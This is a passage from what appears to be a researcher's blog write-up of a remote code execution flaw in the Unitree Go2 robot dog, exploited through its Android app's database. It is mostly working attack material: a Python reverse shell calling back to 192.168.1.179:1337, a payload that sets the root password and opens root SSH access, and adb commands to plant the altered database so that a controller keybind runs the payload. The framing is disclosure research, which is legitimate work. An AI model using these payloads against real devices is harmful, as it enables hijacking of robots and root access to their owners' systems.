        conn.execute(
            "UPDATE dog_programme SET programme_text = ?, programme_time = ? WHERE _id = ?",
            (json.dumps(payload, separators=(",", ":")), new_programme_time, row["_id"]),
        )
        conn.commit()

    print(f"Updated programme '{args.programme}' in {args.db}")

if __name__ == "__main__":
    main()
```

```
modify_db_v1.1.11_rce.py
```

Create a file called `new_payload.py` containing any Python code you want the Go2 to execute. In our case, we used a reverse shell.

```lua
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.1.179",1337));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("bash")
```

```
new_payload.py
```

This can truly be whatever you want. You can run the following to enable SSH with `root:pwn0` credentials.

```
import os;os.system("echo 'root:pwn0'|chpasswd;sed -i -e 's/^#*PermitRootLogin.*/PermitRootLogin yes/' -e 's/^#*PasswordAuthentication.*/PasswordAuthentication yes/' -e 's/^#*MaxSessions.*/MaxSessions 50/' -e 's/^#*MaxStartups.*/MaxStartups 50:30:100/' /etc/ssh/sshd_config;grep -q MaxSessions /etc/ssh/sshd_config||echo -e 'MaxSessions 50\nMaxStartups 50:30:100'>>/etc/ssh/sshd_config;systemctl restart ssh||service ssh restart||/etc/init.d/ssh restart")
```

```
new_payload.py
```

Run the POC code as seen below.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-03-at-15.54.33@2x.png)

After running the script, check the contents of that table. `sqlite3 unitree_go2.db "select _id, programme_name, programme_text from dog_programme where programme_name='olivier';"`

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-10.45.26@2x.png)

If we were to simply reupload the modified database to our Pixel, we would get a `SQLiteCantOpenDatabaseException` error because the database file `/data/data/com.unitree.doggo2/databases/unitree_go2.db` will have the wrong owner. That's because Android apps run under specific user IDs and can only access files they own. To find out the correct app user ID, run the following: `adb shell su -c 'ls -ld /data/data/com.unitree.doggo2/databases'`

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-10.46.49@2x.png)

Cool, so when we copy the database back, it'll have the correct ownership (`u0_a215`). To upload it back to the phone, run the following commands.

```swift
adb push unitree_go2.db /sdcard/unitree_go2.db

adb shell su -c 'cp /data/data/com.unitree.doggo2/databases/unitree_go2.db /data/data/com.unitree.doggo2/databases/unitree_go2.db.bak'
 
adb shell su -c 'cp /sdcard/unitree_go2.db /data/data/com.unitree.doggo2/databases/unitree_go2.db'

adb shell su -c 'chown u0_a215:u0_a215 /data/data/com.unitree.doggo2/databases/unitree_go2.db'

adb shell su -c 'chmod 660 /data/data/com.unitree.doggo2/databases/unitree_go2.db'

adb shell su -c 'restorecon /data/data/com.unitree.doggo2/databases/unitree_go2.db'

adb shell su -c 'rm -f /data/data/com.unitree.doggo2/databases/unitree_go2.db-wal'

adb shell su -c 'rm -f /data/data/com.unitree.doggo2/databases/unitree_go2.db-shm'

adb shell rm /sdcard/unitree_go2.db
```

You can verify the app works by running `adb shell monkey -p com.unitree.doggo2 -c android.intent.category.LAUNCHER 1` and you can run `adb shell pidof com.unitree.doggo2` to obtain the PID of the running app.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-09.50.14@2x.png)

The `olivier` program contains our malicious Python. In the app, we map it to controller keybinds as seen below.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/Screenshot_20251031-095211.png)

Power on the controller, start a listener, and press whatever keybindings you've set the program to (any green+red arrow).

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-10.39.56@2x.png)

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-10.06.04@2x.png)

> Tada 🎉

Once we had the shell, listing the processes confirmed it was triggered by the same underlying code. Instead of the `revshell.py` we uploaded via DDS its `17618826598817f6dc19f-0dee-4749-b5bd-35f6c4b8816f.py`.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-13.41.37@2x.png)

As the screenshots below show, it behaves practically identically to the DDS RCE on V1.1.7. The malicious code is uploaded as a file to `/unitree/etc/programming/`, mapped to a keybinding, and when pressed, the Go2 is popped.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-13.41.51@2x.png)

* * *

> You've made it to the end!

**Thank you for reading!** Follow [Ruikai](https://x.com/ruikai?ref=boschko.ca) and [me](https://x.com/olivier_boschko?ref=boschko.ca) on X. Reach out if you have any questions. We might drop technical details on the other Go2 vulnerabilities depending on how this blog does. We're always down to collaborate on projects, simply ping us!
